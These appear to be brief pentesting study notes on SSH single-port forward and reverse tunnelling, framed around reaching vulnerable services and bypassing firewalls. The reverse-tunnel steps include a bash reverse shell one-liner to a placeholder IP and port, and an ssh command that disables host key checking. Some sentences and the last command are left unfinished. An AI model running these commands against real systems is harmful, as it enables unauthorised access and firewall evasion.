## What is Single Port Tunneling
A method of creating an encrypted ssh connection between host and client through which services ports can be relayed. It is useful when transporting network data of services that use unencrypted protocols like FTP. Also can be used to bypass intermediate firewalls. You are essentially forwarding a TCP port and tunneling the traffic over an SSH connection
Single Port Tunneling is the use of 
## What is a Forward Tunnel
When you have ssh access as a limited user to a host but cannot browse the vulnerable web service
## What is a Reverse Tunnel
A reverse tunnel is when you do not have direct ssh access. In a reverse tunnel, you can host the ssh server on your local machine and create a tunnel through a reverse shell.
## How to set up a Forward Tunnel
You will need to set a listening port on the client machine and on the host, create an ssh connection  
`ssh -N -L 0.0.0.0:9111:10.0.17.200:8111 username@remote_address`  
- N means don't execute a remote command  
- L binds kali local address 0.0.0.0 port 9111 to remote address 10.0.17.200 port 8111 (change this to yours)  
## How to set up a Reverse Tunnel
1. determine your IP on the local host  
2. create a netcat listener on the local host  
3. invoke a bash reverse shell on the remote host `bash -i >&/dev/tcp/IP/PORT 0>&1`
4. catch the shell on the local host  
5. create an ssh tunnel using the following   
`ssh -o StrictHostKeyChecking=no -T -R 7000:localhost:8111 `
